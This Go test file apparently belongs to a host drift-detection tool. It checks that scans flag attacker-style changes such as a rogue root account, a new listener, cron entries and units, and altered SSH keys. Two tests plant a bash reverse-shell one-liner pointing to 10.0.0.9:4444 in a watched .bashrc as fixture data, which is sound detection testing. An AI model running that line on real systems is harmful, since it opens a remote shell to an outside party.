package scan

import (
	"context"
	"encoding/json"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/BenedettoLabs/driftkey/internal/baseline"
	"github.com/BenedettoLabs/driftkey/internal/checks"
	"github.com/BenedettoLabs/driftkey/internal/collect"
	"github.com/BenedettoLabs/driftkey/internal/store"
)

func openStore(t *testing.T) *store.Store {
	t.Helper()
	st, err := store.Open(context.Background(), filepath.Join(t.TempDir(), "dk.db"), "90d")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { st.Close() })
	return st
}

// cleanFacts is a small healthy host.
func cleanFacts() collect.Facts {
	return collect.Facts{
		Host:        collect.Host{Hostname: "web", Kernel: "Linux", Release: "6.8"},
		CollectedAt: time.Now().UTC(),
		Users: []collect.User{
			{Name: "root", UID: 0, Shell: "/bin/bash"},
			{Name: "deploy", UID: 1000, Shell: "/bin/bash"},
		},
		Processes: []collect.Process{
			{PID: 1, Exe: "/usr/lib/systemd/systemd", Comm: "systemd"},
			{PID: 10, Exe: "/usr/sbin/sshd", Comm: "sshd"},
		},
		Sockets: []collect.Socket{{Proto: "tcp", State: "LISTEN", LocalAddr: "0.0.0.0", LocalPort: 22,
			Procs: []collect.SocketProc{{Name: "sshd", PID: 10}}}},
		Cron:  []collect.CronEntry{{Source: "/etc/crontab", User: "root", Schedule: "17 * * * *", Command: "run-parts /etc/cron.hourly"}},
		Units: []collect.Unit{{Name: "ssh.service", Path: "/lib/systemd/system/ssh.service"}},
		Keys:  []collect.AuthKey{{User: "deploy", File: "/home/deploy/.ssh/authorized_keys", Type: "ssh-ed25519", Fingerprint: "SHA256:aaa"}},
	}
}

func run(t *testing.T, st *store.Store, f collect.Facts) *Result {
	t.Helper()
	res, err := Process(context.Background(), st, Meta{Target: "web", User: "root", Addr: "1.2.3.4:22", StartedAt: time.Now(), ReviewAll: true}, f, nil)
	if err != nil {
		t.Fatal(err)
	}
	return res
}

func ids(fs []checks.Finding) map[string]checks.Finding {
	m := map[string]checks.Finding{}
	for _, f := range fs {
		m[f.CheckID] = f
	}
	return m
}

func TestProcessWithoutStoreIsUnchanged(t *testing.T) {
	res := run(t, nil, cleanFacts())
	if res.Mode != "" || res.ScanID != 0 || res.Removed == nil || res.Findings == nil || res.Target != "web" {
		t.Errorf("res = %+v", res)
	}
	data, _ := json.Marshal(res)
	var m map[string]json.RawMessage
	json.Unmarshal(data, &m)
	if string(m["removed"]) != "[]" {
		t.Errorf("removed = %s", m["removed"])
	}
}

func TestDeepThenNormalFlow(t *testing.T) {
	ctx := context.Background()
	st := openStore(t)

	// 1. First scan is deep: everything lands pending, no drift findings.
	f := cleanFacts()
	f.Processes = append(f.Processes, collect.Process{PID: 99, Exe: "/tmp/.x", Comm: ".x", User: "www-data", Cmdline: "/tmp/.x"})
	res := run(t, st, f)
	if res.Mode != ModeDeep || res.ScanID == 0 || res.Baseline.Accepted != 0 || res.ItemsAdded == 0 {
		t.Fatalf("deep scan = mode %s id %d baseline %+v added %d", res.Mode, res.ScanID, res.Baseline, res.ItemsAdded)
	}
	if res.Baseline.Pending+res.Baseline.Suspicious != res.ItemsAdded {
		t.Errorf("baseline %+v vs added %d", res.Baseline, res.ItemsAdded)
	}
	got := ids(res.Findings)
	if p2, ok := got["P2"]; !ok || p2.BaselineStatus != store.FindingSuspect {
		t.Errorf("P2 in deep scan should start suspicious: %+v", res.Findings)
	}
	for _, id := range []string{"N1", "S1", "S2", "S3", "A1", "X1"} {
		if _, ok := got[id]; ok {
			t.Errorf("deep scan raised drift finding %s", id)
		}
	}

	// 2. Scanning again before triage is still deep and adds nothing new.
	res2 := run(t, st, f)
	if res2.Mode != ModeDeep || res2.ItemsAdded != 0 {
		t.Errorf("second pre-triage scan: mode %s added %d", res2.Mode, res2.ItemsAdded)
	}

	// 3. Accept the lot (like `baseline accept`), except the suspicious P2 which stays.
	n, err := AcceptLatest(ctx, st, "web")
	if err != nil || n == 0 {
		t.Fatalf("AcceptLatest = %d, %v", n, err)
	}
	host, _ := st.HostByTarget(ctx, "web")
	c, _ := st.BaselineCounts(ctx, host.ID)
	if c.Pending != 0 || c.Suspicious != 1 || c.Accepted != res.ItemsAdded-1 {
		t.Errorf("after accept: %+v (added %d)", c, res.ItemsAdded)
	}
	// The person looks at the held P2 and accepts it.
	held, _ := st.Baseline(ctx, host.ID, store.StatusSuspicious, "")
	for _, it := range held {
		if err := st.Decide(ctx, host.ID, []store.Decision{{Kind: it.Kind, Key: it.Key, Status: store.StatusAccepted}}); err != nil {
			t.Fatal(err)
		}
	}

	// 4. Same facts again: normal mode, the known P2 is "baselined" and inactive.
	res3 := run(t, st, f)
	if res3.Mode != ModeNormal || res3.ItemsAdded != 0 {
		t.Fatalf("normal scan: mode %s added %d", res3.Mode, res3.ItemsAdded)
	}
	for _, fd := range res3.Findings {
		if fd.BaselineStatus != store.FindingBaselined {
			t.Errorf("finding %s status %s, want baselined", fd.CheckID, fd.BaselineStatus)
		}
	}
	hs, _ := st.Hosts(ctx)
	if hs[0].ActiveFindings != 0 {
		t.Errorf("active findings = %d", hs[0].ActiveFindings)
	}

	// 5. Attacker adds a cron job, unit, key, account, listener and program; removes a user's cron.
	g := cleanFacts()
	g.Processes = append(g.Processes, f.Processes[2], collect.Process{PID: 200, Exe: "/opt/evil/bin", Comm: "evil"})
	g.Cron = append(g.Cron, collect.CronEntry{Source: "/etc/cron.d/x", User: "root", Schedule: "* * * * *", Command: "/tmp/a"})
	g.Units = append(g.Units, collect.Unit{Name: "x.service", Path: "/etc/systemd/system/x.service", ExecStart: "/tmp/x"})
	g.Keys = append(g.Keys, collect.AuthKey{User: "deploy", File: "/home/deploy/.ssh/authorized_keys", Fingerprint: "SHA256:bbb"})
	g.Users = append(g.Users, collect.User{Name: "toor", UID: 0, Shell: "/bin/sh"})
	g.Sockets = append(g.Sockets, collect.Socket{Proto: "tcp", State: "LISTEN", LocalAddr: "0.0.0.0", LocalPort: 4444,
		Procs: []collect.SocketProc{{Name: "evil", PID: 200}}})
	g.Units[0].ExecStart = "/bin/changed" // ssh.service edited
	res4 := run(t, st, g)
	if res4.Mode != ModeNormal {
		t.Fatalf("mode = %s", res4.Mode)
	}
	got = ids(res4.Findings)
	for id, sev := range map[string]checks.Severity{"N1": checks.Medium, "S1": checks.High, "S2": checks.High, "S3": checks.High, "A1": checks.Critical, "X1": checks.Low} {
		f, ok := got[id]
		if ok && id != "S2" && f.Severity != sev { // two S2 findings; severities are covered in baseline tests
			t.Errorf("%s severity = %s, want %s", id, f.Severity, sev)
		}
		if !ok {
			t.Errorf("missing %s in %v", id, res4.Findings)
			continue
		}
		// High and critical drift starts suspicious so bulk accepts skip it.
		want := store.FindingNew
		if f.Severity.Rank() >= checks.High.Rank() {
			want = store.FindingSuspect
		}
		if f.BaselineStatus != want || f.Detail == "" || f.Technique == "" {
			t.Errorf("%s = %+v, want status %s", id, f, want)
		}
	}
	if len(res4.Findings) > 0 && res4.Findings[0].CheckID != "A1" {
		t.Errorf("critical first, got %s", res4.Findings[0].CheckID)
	}
	nS2 := 0
	for _, fd := range res4.Findings {
		if fd.CheckID == "S2" {
			nS2++
		}
	}
	if nS2 != 2 {
		t.Errorf("S2 findings = %d, want new + changed", nS2)
	}
	if res4.Baseline.Pending == 0 {
		t.Errorf("new items should be pending: %+v", res4.Baseline)
	}

	// 6. Next scan with the same attacker state: pending items are not
	// re-raised, suspicious (high and critical) ones are, as still present.
	res5 := run(t, st, g)
	reraised := map[string]bool{}
	for _, fd := range res5.Findings {
		if fd.BaselineStatus == store.FindingBaselined {
			continue
		}
		if fd.BaselineStatus != store.FindingSuspect || fd.Severity.Rank() < checks.High.Rank() ||
			!strings.HasPrefix(fd.Title, "Still present, not cleared yet: ") {
			t.Errorf("unexpected re-raise: %+v", fd)
		}
		reraised[fd.CheckID] = true
	}
	for _, id := range []string{"S1", "S3", "A1"} {
		if !reraised[id] {
			t.Errorf("%s not re-raised: %+v", id, res5.Findings)
		}
	}
	if s3 := ids(res5.Findings)["S3"]; !strings.Contains(s3.Title, ": SSH key can log in") {
		t.Errorf("S3 title = %q", s3.Title)
	}
	if bulk, err := st.ReviewItems(ctx, host.ID); err != nil {
		t.Fatal(err)
	} else {
		for _, it := range bulk {
			if it.Kind == baseline.KindCron && it.Status != store.StatusSuspicious {
				t.Errorf("new cron job should wait as suspicious: %+v", it)
			}
		}
	}

	// 7. The analyst marks the new account suspicious: it is reported again.
	if err := st.Decide(ctx, host.ID, []store.Decision{{Kind: baseline.KindUser, Key: "toor:0:/bin/sh", Status: store.StatusSuspicious}}); err != nil {
		t.Fatal(err)
	}
	res6 := run(t, st, g)
	if a1, ok := ids(res6.Findings)["A1"]; !ok || a1.BaselineStatus != store.FindingSuspect {
		t.Errorf("suspicious account not re-raised: %+v", res6.Findings)
	}

	// 8. Original state again: the attacker's items are gone from the host.
	// Only accepted items count as removed, and they leave the baseline.
	h := cleanFacts()
	h.Users = h.Users[:1] // deploy account removed (it was accepted)
	res7 := run(t, st, h)
	foundUser := false
	for _, r := range res7.Removed {
		if r.Kind == baseline.KindUser && r.Data["name"] == "deploy" {
			foundUser = true
		}
		if r.Kind == baseline.KindProcessExe || r.Kind == baseline.KindFinding {
			t.Errorf("quiet kind reported removed: %+v", r)
		}
	}
	if !foundUser {
		t.Errorf("removed user not reported: %+v", res7.Removed)
	}
	// Undecided items that are gone leave the review queue; detections
	// flagged suspicious stay for the analyst.
	left, err := st.ReviewItems(ctx, host.ID)
	if err != nil {
		t.Fatal(err)
	}
	for _, it := range left {
		if it.Kind == baseline.KindListener || it.Kind == baseline.KindProcessExe {
			t.Errorf("vanished pending item still waits for review: %+v", it)
		}
	}
	keptCron := false
	for _, it := range left {
		keptCron = keptCron || it.Kind == baseline.KindCron
	}
	if !keptCron {
		t.Errorf("vanished suspicious cron job dropped from review: %+v", left)
	}
	res8 := run(t, st, h)
	for _, r := range res8.Removed {
		if r.Kind == baseline.KindUser {
			t.Errorf("removed item reported twice: %+v", r)
		}
	}
}

func TestChangedUnitIsNotNewUnit(t *testing.T) {
	ctx := context.Background()
	st := openStore(t)
	run(t, st, cleanFacts())
	if _, err := AcceptLatest(ctx, st, "web"); err != nil {
		t.Fatal(err)
	}
	f := cleanFacts()
	f.Units[0].ExecStart = "/bin/other"
	res := run(t, st, f)
	s2 := ids(res.Findings)["S2"]
	if s2.CheckID == "" || s2.Evidence["previous_exec_start"] != "" {
		t.Fatalf("no S2: %+v", res.Findings)
	}
	host, _ := st.HostByTarget(ctx, "web")
	items, _ := st.Baseline(ctx, host.ID, store.StatusPending, baseline.KindUnit)
	if len(items) != 1 {
		t.Errorf("changed unit should be pending again: %+v", items)
	}
}

func TestRecordFailureAndLoad(t *testing.T) {
	ctx := context.Background()
	st := openStore(t)
	id := RecordFailure(ctx, st, "down", time.Now(), context.DeadlineExceeded)
	if id == 0 {
		t.Fatal("no id")
	}
	res, rec, err := Load(ctx, st, id)
	if err != nil || res != nil || rec.Status != store.ScanError || rec.Error == "" {
		t.Errorf("res %v rec %+v err %v", res, rec, err)
	}

	live := run(t, st, cleanFacts())
	loaded, _, err := Load(ctx, st, live.ScanID)
	if err != nil {
		t.Fatal(err)
	}
	if loaded.Mode != ModeDeep || loaded.Hostname != "web" || len(loaded.Users) != 2 || loaded.Counts.Users != 2 ||
		loaded.Target != "web" || loaded.ItemsAdded != live.ItemsAdded || loaded.Addr != "1.2.3.4:22" || loaded.Removed == nil {
		t.Errorf("loaded = %+v", loaded)
	}
	a, _ := json.Marshal(live.Findings)
	b, _ := json.Marshal(loaded.Findings)
	if string(a) != string(b) {
		t.Errorf("findings differ:\n%s\n%s", a, b)
	}
}

func TestDeepScanAcceptsLowRisk(t *testing.T) {
	ctx := context.Background()
	st := openStore(t)
	f := cleanFacts()
	f.Processes = append(f.Processes, collect.Process{PID: 300, Exe: "/tmp/.x", Comm: ".x", User: "nobody", Cmdline: "/tmp/.x"})
	res, err := Process(ctx, st, Meta{Target: "web", StartedAt: time.Now()}, f, nil)
	if err != nil {
		t.Fatal(err)
	}
	if res.Mode != ModeDeep || res.AutoAccepted == 0 || res.AutoAccepted >= res.ItemsAdded {
		t.Fatalf("mode %s added %d auto %d", res.Mode, res.ItemsAdded, res.AutoAccepted)
	}
	host, _ := st.HostByTarget(ctx, "web")
	left, err := st.ReviewItems(ctx, host.ID)
	if err != nil {
		t.Fatal(err)
	}
	if len(left) != res.ItemsAdded-res.AutoAccepted {
		t.Errorf("review %d, want %d", len(left), res.ItemsAdded-res.AutoAccepted)
	}
	for _, it := range left {
		if baseline.LowRisk(baseline.Item{Kind: it.Kind, Key: it.Key, Data: map[string]string{}}) && it.Kind != baseline.KindProcessExe {
			t.Errorf("low-risk item left for review: %+v", it)
		}
	}
	// The next scan is normal: the auto-accepted items form the baseline.
	res2, err := Process(ctx, st, Meta{Target: "web", StartedAt: time.Now()}, f, nil)
	if err != nil {
		t.Fatal(err)
	}
	if res2.Mode != ModeNormal {
		t.Errorf("second scan mode = %s", res2.Mode)
	}
}

func TestUnitLinkFirstRecordedIsNotDrift(t *testing.T) {
	ctx := context.Background()
	st := openStore(t)
	run(t, st, cleanFacts())
	if _, err := AcceptLatest(ctx, st, "web"); err != nil {
		t.Fatal(err)
	}
	f := cleanFacts()
	f.Units[0].Link = "/usr/lib/systemd/system/ssh.service"
	if s2 := ids(run(t, st, f).Findings)["S2"]; s2.CheckID != "" {
		t.Errorf("link recorded for the first time raised S2: %+v", s2)
	}
	f.Units[0].Link = "/opt/evil/ssh.service"
	if s2 := ids(run(t, st, f).Findings)["S2"]; s2.CheckID == "" {
		t.Error("retargeted unit link did not raise S2")
	}
}

func TestSeenInLatest(t *testing.T) {
	st := openStore(t)
	ctx := context.Background()
	f := cleanFacts()
	run(t, st, f)
	h, err := st.HostByTarget(ctx, "web")
	if err != nil {
		t.Fatal(err)
	}
	items, err := st.ReviewItems(ctx, h.ID)
	if err != nil || len(items) == 0 {
		t.Fatalf("review items: %v %v", items, err)
	}
	var key string
	for _, it := range items {
		if it.Kind == baseline.KindSSHKey {
			key = it.Kind + "\x00" + it.Key
		}
	}
	if seen := SeenInLatest(ctx, st, h.ID); !seen[key] {
		t.Fatalf("key not seen: %q", key)
	}
	f.Keys = nil
	run(t, st, f)
	if seen := SeenInLatest(ctx, st, h.ID); seen == nil || seen[key] {
		t.Error("removed key still seen")
	}
}

func TestChangedFileIsDrift(t *testing.T) {
	st := openStore(t)
	f := cleanFacts()
	f.Files = []collect.WatchedFile{{Path: "/root/.bashrc", SHA256: strings.Repeat("a", 64), Lines: []string{"alias ll='ls -l'"}}}
	run(t, st, f)
	if _, err := AcceptLatest(context.Background(), st, "web"); err != nil {
		t.Fatal(err)
	}
	f.Files[0].SHA256 = strings.Repeat("b", 64)
	f.Files[0].Lines = append(f.Files[0].Lines, "bash -i >& /dev/tcp/10.0.0.9/4444 0>&1")
	res := run(t, st, f)
	got := ids(res.Findings)
	s4, ok := got["S4"]
	if !ok || s4.Severity != checks.High || !strings.HasPrefix(s4.Title, "Changed") {
		t.Errorf("findings = %+v", res.Findings)
	}
}

// Putting a file back is reported as that, and only a person settles it.
func TestAChangeThatIsTakenBack(t *testing.T) {
	ctx := context.Background()
	for _, risky := range []bool{true, false} {
		st := openStore(t)
		f := cleanFacts()
		good := collect.WatchedFile{Path: "/root/.bashrc", SHA256: strings.Repeat("a", 64), Owner: "root", Mode: "644", Lines: []string{"alias ll='ls -l'"}}
		bad := good
		bad.SHA256, bad.Lines = strings.Repeat("b", 64), []string{"alias la='ls -a'"}
		if risky {
			bad.Lines = []string{"bash -i >& /dev/tcp/10.0.0.9/4444 0>&1"}
		}
		scan := func(w collect.WatchedFile) (checks.Finding, *Result) {
			f.Files = []collect.WatchedFile{w}
			r := run(t, st, f)
			return ids(r.Findings)["S4"], r
		}
		accept := func() {
			if _, err := AcceptLatest(ctx, st, "web"); err != nil {
				t.Fatal(err)
			}
		}
		scan(good)
		accept()
		scan(bad)
		back, r := scan(good)
		if !strings.HasPrefix(back.Title, "Changed, and now back") || back.Severity != checks.Medium || back.BaselineStatus == store.FindingBaselined || back.Evidence["previous_sha256"] != "" {
			t.Errorf("risky %v: %+v", risky, back)
		}
		if r.Baseline.Pending+r.Baseline.Suspicious == 0 {
			t.Errorf("risky %v: settled without a person: %+v", risky, r.Baseline)
		}
		// Held as suspicious, it stays on every scan, as what it is.
		if again, _ := scan(good); risky && !strings.HasPrefix(again.Title, "Changed, and now back") {
			t.Errorf("%+v", again)
		}
		// The bad content again is no less than before.
		if bad, _ := scan(bad); !strings.HasPrefix(bad.Title, "Changed") || strings.HasPrefix(bad.Title, "Changed, and") || risky && bad.Severity != checks.High {
			t.Errorf("risky %v: %+v", risky, bad)
		}
		// Other rights are not the same file.
		open := good
		open.Mode = "666"
		if o, _ := scan(open); strings.Contains(o.Title, "now back") {
			t.Errorf("%+v", o)
		}
	}
}

// What a person stopped trusting is not "what was accepted".
func TestTakenBackAfterAnotherDecision(t *testing.T) {
	ctx := context.Background()
	st := openStore(t)
	f := cleanFacts()
	file := func(c string) []collect.WatchedFile {
		return []collect.WatchedFile{{Path: "/root/.bashrc", SHA256: strings.Repeat(c, 64), Lines: []string{"alias " + c}}}
	}
	decide := func(status string) {
		h, err := st.HostByTarget(ctx, "web")
		if err != nil {
			t.Fatal(err)
		}
		if err := st.Decide(ctx, h.ID, []store.Decision{{Kind: baseline.KindFile, Key: "/root/.bashrc", Status: status}}); err != nil {
			t.Fatal(err)
		}
	}
	f.Files = file("a")
	run(t, st, f)
	if _, err := AcceptLatest(ctx, st, "web"); err != nil {
		t.Fatal(err)
	}
	f.Files = file("b")
	run(t, st, f)
	decide(store.StatusAccepted)
	decide(store.StatusSuspicious)
	f.Files = file("a")
	if got := ids(run(t, st, f).Findings)["S4"]; got.Title == "" || strings.Contains(got.Title, "now back") {
		t.Errorf("%+v", got)
	}
}
